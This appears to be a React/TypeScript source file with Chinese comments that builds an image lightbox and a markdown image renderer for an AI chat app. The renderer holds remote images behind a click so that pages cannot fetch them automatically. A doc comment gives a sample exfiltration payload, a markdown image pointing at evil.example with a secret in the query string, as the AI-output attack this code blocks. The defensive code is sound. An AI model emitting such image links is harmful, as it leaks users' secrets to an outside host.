"use client";

/**
 * 统一图片组件 + 站内全屏预览（lightbox）
 *
 * 全站涉及图片展示的地方（贴图缩略图、事件流已发送图、context-docs 图片 doc）统一走 `ImageThumb`、
 * 点击在站内弹大图（不再 `<a target="_blank">` 跳系统浏览器——Electron 壳里那是跳出 app、体验差）。
 *
 * 组成：
 * - `ImagePreviewProvider`：挂在 providers.tsx 根、持 lightbox 状态、渲染全屏 overlay
 * - `useImagePreview()`：暴露 `open(images, index)`、任意组件可手动唤起
 * - `ImageThumb`：统一缩略图（点击进 lightbox、可选 onRemove 显示移除 X、可传同组图支持左右切换）
 *
 * lightbox 自绘（不引库）：点背景 / Esc / 右上 X 关、多图左右切换 + 键盘 ←→、open 期间锁 body 滚动；
 * 大图上右键可「复制图片」（PNG 写进系统剪贴板，见 lib/copy-image）；
 * 打开时焦点移进灯箱（`ImageLightbox`）、关闭时还给触发它的元素。
 */

import {
  createContext,
  useCallback,
  useContext,
  useEffect,
  useRef,
  useState,
  useSyncExternalStore,
  type ReactNode,
} from "react";
import { ChevronLeft, ChevronRight, Copy, ImageDown, X } from "lucide-react";
import { toast } from "sonner";

import {
  ContextMenu,
  ContextMenuContent,
  ContextMenuItem,
  ContextMenuTrigger,
} from "@/components/ui/context-menu";
import { Tooltip } from "@/components/ui/tooltip";
import { copyImageToClipboard } from "@/lib/copy-image";
import { toLoadableImageSrc } from "@/lib/local-image-src";
import {
  blockedImageText,
  classifyLoadableImageSrc,
  displayImageAlt,
  isRemoteImageLoaded,
  markRemoteImageLoaded,
  remoteImageAriaLabel,
  remoteImageButtonText,
  remoteImageInlineText,
  subscribeRemoteImageLoaded,
  type ImageSrcGate,
} from "@/lib/remote-image-gate";
import { isUncLikePath } from "@/lib/unc-path";
import { cn } from "@/lib/utils";

export interface PreviewImage {
  src: string;
  alt?: string;
  title?: string;
}

interface ImagePreviewContextValue {
  /** 打开 lightbox：传整组图 + 初始索引（单图传长度 1 的数组即可） */
  open: (images: PreviewImage[], index?: number) => void;
}

const ImagePreviewContext = createContext<ImagePreviewContextValue | null>(null);

/**
 * 外层已经是链接 / 按钮时为 true（`[![alt](img)](href)` 的徽章 / 二维码写法）。
 * MarkdownImage 据此退回改前的 `<img onClick>`：button 套 a / button 是无效 HTML、多一个 Tab 停靠点，
 * 焦点在内层按钮上按 Enter 还会同时触发灯箱和链接。
 */
const InsideInteractiveContext = createContext(false);

/** 包住链接 / 按钮的子内容（markdown-link.tsx 用）；本身不渲染任何 DOM */
export const InsideInteractive = ({ children }: { children: ReactNode }) => (
  <InsideInteractiveContext.Provider value>{children}</InsideInteractiveContext.Provider>
);

export const useImagePreview = (): ImagePreviewContextValue => {
  const ctx = useContext(ImagePreviewContext);
  if (!ctx) {
    throw new Error("useImagePreview 必须在 ImagePreviewProvider 内使用");
  }
  return ctx;
};

interface PreviewState {
  images: PreviewImage[];
  index: number;
}

interface ImageLightboxProps {
  images: PreviewImage[];
  index: number;
  onClose: () => void;
  /** 环形切换：-1 上一张 / +1 下一张 */
  onGo: (delta: number) => void;
}

/**
 * 全屏灯箱本体。从 Provider 里抽出来（导出仅为测试能直接渲染 / 驱动它），好让「打开时把焦点移进来、
 * 关闭时还给原来的元素」跟着灯箱的挂载 / 卸载走（R14 Q19-02）：
 *  - 以前打开后焦点还留在触发它的缩略图上：键盘 / 读屏用户按 Tab 会在被遮住的页面里乱跳，关闭后焦点也丢了；
 *  - 焦点放在容器上（tabIndex=-1），不放关闭键：用空格键「打开」要到松开时才算一次点击，
 *    焦点若已落在关闭键上，松开空格就把刚打开的灯箱又关掉；
 *  - effect 依赖写死 []：只在挂载 / 卸载各跑一次，左右切图（还是同一个灯箱实例）不会把焦点抢回来。
 */
export const ImageLightbox = ({ images, index, onClose, onGo }: ImageLightboxProps) => {
  const rootRef = useRef<HTMLDivElement>(null);

  useEffect(() => {
    const prev = document.activeElement as HTMLElement | null;
    const root = rootRef.current;
    root?.focus();
    const onKeyDown = (e: KeyboardEvent) => {
      if (e.key !== "Tab" || !root) return;
      const focusables = Array.from(
        root.querySelectorAll<HTMLElement>(
          'button:not([disabled]), [href], input:not([disabled]), [tabindex]:not([tabindex="-1"])',
        ),
      );
      if (focusables.length === 0) {
        e.preventDefault();
        root.focus();
        return;
      }
      const first = focusables[0]!;
      const last = focusables[focusables.length - 1]!;
      const active = document.activeElement as HTMLElement | null;
      if (e.shiftKey) {
        if (!active || active === root || active === first || !root.contains(active)) {
          e.preventDefault();
          last.focus();
        }
      } else if (!active || active === last || !root.contains(active)) {
        e.preventDefault();
        first.focus();
      }
    };
    if (typeof window !== "undefined") {
      window.addEventListener("keydown", onKeyDown, true);
    }
    return () => {
      if (typeof window !== "undefined") {
        window.removeEventListener("keydown", onKeyDown, true);
      }
      // 触发它的元素可能已经不在页面上了（比如点开的那张缩略图被重渲染掉）：不在就不还
      if (prev?.isConnected) prev.focus();
    };
  }, []);

  const current = images[index];
  if (!current) return null;
  const multi = images.length > 1;

  const copyCurrent = () => {
    void copyImageToClipboard(current.src).then(
      () => toast.success("已复制图片"),
      (e: unknown) => toast.error(e instanceof Error ? e.message : "复制图片失败"),
    );
  };

  return (
    // z 取高于 Dialog（base-ui dialog 约 z-50）、保证从弹窗里点图也能盖住；
    // top-14（56px）严格落在 AppHeader / Windows 原生 titleBarOverlay（高 56px）下方：
    // 顶部标题栏保持独立可见，避免 Windows 用户把窗口右上角原生 × 误当成图片预览遮罩的关闭按钮。
    // [-webkit-app-region:no-drag]：防止 Electron 拖拽区吞掉遮罩内点击。
    <div
      ref={rootRef}
      className="fixed inset-x-0 top-14 bottom-0 z-200 flex items-center justify-center border-t border-white/15 bg-black/85 px-14 pt-12 pb-20 backdrop-blur-sm outline-none [-webkit-app-region:no-drag]"
      onClick={onClose}
      role="dialog"
      aria-modal="true"
      aria-label="图片预览"
      tabIndex={-1}
    >
      {/* 顶部左上角文件名 / 关闭提示（远离 Windows 右上角窗口关闭键） */}
      {(current.title || current.alt) && (
        <div
          onClick={(e) => e.stopPropagation()}
          className="pointer-events-none absolute top-4 left-4 max-w-[60%] truncate rounded-full bg-black/50 px-3 py-1 text-xs text-white/85 backdrop-blur-sm"
        >
          {current.title ?? current.alt}
        </div>
      )}

      {/* 多图：左右切换（垂直居中） */}
      {multi && (
        <>
          <button
            type="button"
            onClick={(e) => {
              e.stopPropagation();
              onGo(-1);
            }}
            className="absolute left-4 top-1/2 flex size-10 -translate-y-1/2 cursor-pointer items-center justify-center rounded-full bg-white/10 text-white transition-colors hover:bg-white/20"
            aria-label="上一张"
          >
            <ChevronLeft className="size-6" />
          </button>
          <button
            type="button"
            onClick={(e) => {
              e.stopPropagation();
              onGo(1);
            }}
            className="absolute right-4 top-1/2 flex size-10 -translate-y-1/2 cursor-pointer items-center justify-center rounded-full bg-white/10 text-white transition-colors hover:bg-white/20"
            aria-label="下一张"
          >
            <ChevronRight className="size-6" />
          </button>
        </>
      )}

      {/* 大图：点图本身不关（只点背景关）；右键 → 复制图片。
          外层必须给出确定尺寸（h-full w-full min-h-0 min-w-0），否则 img 的 max-h-full 在 auto 高 flex 子项里会失效、导致竖长图上下溢出并压住底部操作栏。
          菜单弹层在 portal 里、但 React 事件仍会沿组件树冒泡到根的 onClick（= 关灯箱）——Content 上显式拦住；
          positionerClassName 把菜单抬到灯箱（z-200）之上，不然会被盖在灯箱底下 */}
      <ContextMenu>
        <ContextMenuTrigger
          render={
            <div className="flex h-full w-full min-h-0 min-w-0 items-center justify-center overflow-hidden" />
          }
        >
          {/* eslint-disable-next-line @next/next/no-img-element */}
          <img
            src={current.src}
            alt={current.alt ?? ""}
            onClick={(e) => e.stopPropagation()}
            className="max-h-full max-w-full rounded-md object-contain shadow-2xl"
          />
        </ContextMenuTrigger>
        <ContextMenuContent
          positionerClassName="z-210"
          className="min-w-36"
          onClick={(e) => e.stopPropagation()}
        >
          <ContextMenuItem onClick={copyCurrent}>
            <Copy className="size-3.5" />
            复制图片
          </ContextMenuItem>
        </ContextMenuContent>
      </ContextMenu>

      {/* 底部居中悬浮操作条：把关闭按钮放在视觉中心下方并明确标注「关闭预览 · Esc」，
          彻底避开右上角与 Windows 窗口原生关闭按钮的视觉混淆 */}
      <div
        onClick={(e) => e.stopPropagation()}
        className="absolute bottom-5 left-1/2 z-10 flex -translate-x-1/2 items-center gap-1.5 rounded-full border border-white/15 bg-neutral-900/85 px-2.5 py-1.5 text-white shadow-xl backdrop-blur-md"
      >
        {multi && (
          <>
            <span className="px-2 text-xs tabular-nums text-white/85">
              {index + 1} / {images.length}
            </span>
            <span aria-hidden className="h-4 w-px bg-white/15" />
          </>
        )}
        <button
          type="button"
          onClick={copyCurrent}
          className="inline-flex cursor-pointer items-center gap-1.5 rounded-full px-2.5 py-1 text-xs text-white/90 transition-colors hover:bg-white/15 hover:text-white focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-white/60"
        >
          <Copy className="size-3.5" />
          <span>复制图片</span>
        </button>
        <span aria-hidden className="h-4 w-px bg-white/15" />
        <button
          type="button"
          onClick={onClose}
          className="inline-flex cursor-pointer items-center gap-1.5 rounded-full bg-white/15 px-3 py-1 text-xs font-medium text-white transition-colors hover:bg-white/25 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-white/60"
          aria-label="关闭"
        >
          <X className="size-3.5" />
          <span>关闭预览</span>
          <kbd className="rounded bg-white/15 px-1 py-0.5 font-mono text-[11px] leading-none text-white/80">
            Esc
          </kbd>
        </button>
      </div>
    </div>
  );
};

export const ImagePreviewProvider = ({ children }: { children: ReactNode }) => {
  // 当前预览态：null = 关闭；非 null = 展示 images[index]
  const [state, setState] = useState<PreviewState | null>(null);

  const open = useCallback((images: PreviewImage[], index = 0) => {
    if (images.length === 0) return;
    setState({
      images,
      index: Math.max(0, Math.min(index, images.length - 1)),
    });
  }, []);

  const close = useCallback(() => setState(null), []);

  // 切换：环形（首尾相接）、delta=-1 上一张 / +1 下一张
  const go = useCallback((delta: number) => {
    setState((s) => {
      if (!s) return s;
      const n = s.images.length;
      return { ...s, index: (s.index + delta + n) % n };
    });
  }, []);

  // 键盘 Esc 关 / ←→ 切换；open 期间锁 body 滚动（关了还原）
  // ⚠️ capture 阶段监听 + ESC 时 stopImmediatePropagation：lightbox 永远在最上层
  // （z-200、常常从 base-ui Dialog 里点图唤起）、ESC 必须抢在底层 Dialog 的 dismiss
  // 处理之前关掉自己、并拦住事件别让它继续传到 Dialog——否则会出现用户实测的反向顺序
  // 「第一次 ESC 关了底层再聊聊弹窗、第二次 ESC 才关图片预览」。capture 让本监听最先拿到
  // 事件、stopImmediatePropagation 切断后续所有 keydown 监听（含 base-ui 挂 document 上的）。
  useEffect(() => {
    if (!state) return;
    const onKey = (e: KeyboardEvent) => {
      if (e.key === "Escape") {
        e.preventDefault();
        e.stopImmediatePropagation();
        close();
      } else if (e.key === "ArrowLeft") go(-1);
      else if (e.key === "ArrowRight") go(1);
    };
    window.addEventListener("keydown", onKey, true);
    const prevOverflow = document.body.style.overflow;
    document.body.style.overflow = "hidden";
    return () => {
      window.removeEventListener("keydown", onKey, true);
      document.body.style.overflow = prevOverflow;
    };
  }, [state, close, go]);

  return (
    <ImagePreviewContext.Provider value={{ open }}>
      {children}
      {state && (
        <ImageLightbox images={state.images} index={state.index} onClose={close} onGo={go} />
      )}
    </ImagePreviewContext.Provider>
  );
};

interface ImageThumbProps {
  /** 缩略图 src（一般跟大图同源、内部静态 / dataUrl 都行） */
  src: string;
  alt?: string;
  /** 悬浮提示（默认用 alt） */
  title?: string;
  /** 缩略图框样式（覆盖默认 size-14 rounded-md border bg-card） */
  className?: string;
  /** img 元素样式（覆盖默认 size-full object-cover） */
  imgClassName?: string;
  /** 传了就在右上角显示移除 X（发送前预览用） */
  onRemove?: () => void;
  /** 同组图（lightbox 内左右切换整组）；不传则只预览自己 */
  group?: PreviewImage[];
  /** 自己在 group 里的索引 */
  index?: number;
  /** 大图源（默认 = src；缩略图和大图不同源时传） */
  previewSrc?: string;
}

export const ImageThumb = ({
  src,
  alt,
  title,
  className,
  imgClassName,
  onRemove,
  group,
  index = 0,
  previewSrc,
}: ImageThumbProps) => {
  const { open } = useImagePreview();

  const handleOpen = () => {
    if (group && group.length > 0) open(group, index);
    else open([{ src: previewSrc ?? src, alt, title }], 0);
  };

  return (
    // 悬浮提示走 Tooltip（规范：不用原生 title=）；content 为空时 Tooltip 直接返回子元素
    <Tooltip content={title ?? alt}>
      <div
        className={cn(
          "group relative size-14 overflow-hidden rounded-md border bg-card",
          className,
        )}
      >
        <button
          type="button"
          onClick={handleOpen}
          className="block size-full cursor-zoom-in"
          aria-label="查看大图"
        >
          {/* eslint-disable-next-line @next/next/no-img-element */}
          <img
            src={src}
            alt={alt ?? ""}
            loading="lazy"
            className={cn("size-full object-cover", imgClassName)}
          />
        </button>
        {onRemove && (
          <button
            type="button"
            onClick={onRemove}
            className="absolute right-0.5 top-0.5 flex size-4 items-center justify-center rounded-full bg-black/60 text-white opacity-0 transition-opacity group-hover:opacity-100"
            aria-label="移除"
          >
            <X className="size-3" />
          </button>
        )}
      </div>
    </Tooltip>
  );
};

/**
 * 已确认可以加载的 markdown 图的渲染树（**纯函数、不含 hook**——MarkdownImage 与 RemoteMarkdownImage 共用，
 * 调用方各自取好 `open` / `insideInteractive` 传进来；tests/b64-review-gaps 靠「直接调函数体就能展开元素树」驱动它）。
 */
const renderLoadedMarkdownImage = ({
  url,
  alt,
  title,
  open,
  insideInteractive,
}: {
  url: string;
  alt?: string;
  title?: string;
  open: ImagePreviewContextValue["open"];
  insideInteractive: boolean;
}) => {
  if (insideInteractive) {
    // 外层已是链接 / 按钮：保持改前的写法（img 自己带 onClick），不再套 button
    return (
      <Tooltip content={title ?? alt}>
        {/* eslint-disable-next-line @next/next/no-img-element */}
        <img
          src={url}
          alt={alt ?? ""}
          loading="lazy"
          onClick={() => open([{ src: url, alt, title }])}
          className="my-2 max-h-80 max-w-full cursor-zoom-in rounded-md border object-contain"
        />
      </Tooltip>
    );
  }
  // 点开大图的是一个真 <button>（R14 Q19-02）：以前是 <img onClick>——键盘 Tab 不到、读屏也不报「可点」，
  // 灯箱对只用键盘的人整个不可达；名字带上图的 alt，读屏才知道点的是哪一张
  return (
    <Tooltip content={title ?? alt}>
      <button
        type="button"
        onClick={() => open([{ src: url, alt, title }])}
        aria-label={alt ? `查看大图:${alt}` : "查看大图"}
        className="block w-fit max-w-full cursor-zoom-in"
      >
        {/* eslint-disable-next-line @next/next/no-img-element */}
        <img
          src={url}
          alt={alt ?? ""}
          loading="lazy"
          className="my-2 max-h-80 max-w-full rounded-md border object-contain"
        />
      </button>
    </Tooltip>
  );
};

/**
 * 远程（http / https）markdown 图：**默认只渲染占位，不渲染 `<img>`、不发任何请求**；用户点了才加载。
 *
 * 防的是「AI 输出 `![](https://evil.example/p?d=<密钥>)`、渲染时浏览器自动请求、把数据带出去」（见 lib/remote-image-gate）。
 * 占位里没有该 URL 的 src / srcset / background-image；URL 只存在于 gate.key（内存里）和用户点击之后的 `<img src>`。
 * 流式输出中的半截 URL 同理：占位不发请求，点之前什么都不会发生。
 *
 * 「已加载」存模块级 Set（useSyncExternalStore 订阅）：虚拟列表重新挂载这一行时不会又变回占位，
 * 同一 URL 的多个占位点一个全部翻成图。
 *
 * 外层已是链接 / 按钮（`[![alt](远程图)](href)`）时：只给文本占位、不给加载按钮——
 * 按钮套 a 是无效 HTML，且这一下点击本来就该是跳转。要看图就点链接。
 */
const RemoteMarkdownImage = ({
  gate,
  alt,
  title,
}: {
  gate: Extract<ImageSrcGate, { kind: "remote" }>;
  alt?: string;
  title?: string;
}) => {
  const { open } = useImagePreview();
  const insideInteractive = useContext(InsideInteractiveContext);
  const loaded = useSyncExternalStore(
    subscribeRemoteImageLoaded,
    () => isRemoteImageLoaded(gate.key),
    () => isRemoteImageLoaded(gate.key),
  );
  if (loaded) {
    // 渲染规范化后的 URL（与 gate.key 同一个）：判定的和浏览器会请求的是同一个地址
    return renderLoadedMarkdownImage({ url: gate.key, alt, title, open, insideInteractive });
  }
  if (insideInteractive) {
    return <span className="text-muted-foreground">{remoteImageInlineText(gate.host, alt)}</span>;
  }
  const altText = displayImageAlt(alt);
  return (
    <button
      type="button"
      onClick={() => markRemoteImageLoaded(gate.key)}
      aria-label={remoteImageAriaLabel(gate.host, alt)}
      className="my-1 inline-flex max-w-full items-center gap-1.5 rounded-md border border-dashed bg-muted/30 px-2.5 py-1.5 text-left text-xs text-muted-foreground transition-colors hover:bg-muted hover:text-foreground focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-ring"
    >
      <ImageDown className="size-3.5 shrink-0" aria-hidden />
      <span className="shrink-0">{remoteImageButtonText(gate.host)}</span>
      {altText && <span className="min-w-0 truncate">{altText}</span>}
    </button>
  );
};

/**
 * markdown 正文里的图片（`![alt](src)`）统一渲染器——给 ReactMarkdown / Streamdown 的 `components={{ img }}`。
 *
 * markdown 图按自然尺寸内联展示（不是固定缩略图）、但同样点击进 lightbox 看大图。
 * 所有 Streamdown 实例都要配上 a+img（+ rehypeRewriteLocalImages）；本地路径转换见
 * `@/lib/local-image-src`（AST 层 sanitize 前也会改写，防 file:// 被剥掉）。
 *
 * 前端安全硬化：远程 http(s) 图**默认不加载、点击才加载**（{@link RemoteMarkdownImage}），
 * 畸形 / 不安全 URL 不渲染图片（只给文本占位）；data: / blob: / 站内路径（含 /api/local-image）照旧。
 * 判定在 `@/lib/remote-image-gate`。artifact-panel / 修订视图（baseComponents）与 MarkdownText 共用这一个入口。
 */
export const MarkdownImage = ({
  src,
  alt,
  title,
}: {
  src?: string | Blob;
  alt?: string;
  title?: string;
}) => {
  const { open } = useImagePreview();
  const insideInteractive = useContext(InsideInteractiveContext);
  // src 可能是 string（url / dataUrl）；react-markdown 类型上带 Blob、运行时基本是 string
  const url = typeof src === "string" ? toLoadableImageSrc(src) : "";
  if (!url) {
    // UNC 形态是被安全守卫有意挡掉的（见 lib/unc-path）：别静默吞成空白，给个看得见的占位（R12-03），
    // 与 BlockedMarkdownImage 同款朴素文案
    if (typeof src === "string" && isUncLikePath(src)) {
      return <span className="text-muted-foreground">[图片：网络路径不支持预览]</span>;
    }
    return null;
  }
  const gate = classifyLoadableImageSrc(url);
  if (gate.kind === "blocked") {
    return <span className="text-muted-foreground">{blockedImageText(alt)}</span>;
  }
  if (gate.kind === "remote") {
    return <RemoteMarkdownImage gate={gate} alt={alt} title={title} />;
  }
  return renderLoadedMarkdownImage({ url: gate.src, alt, title, open, insideInteractive });
};
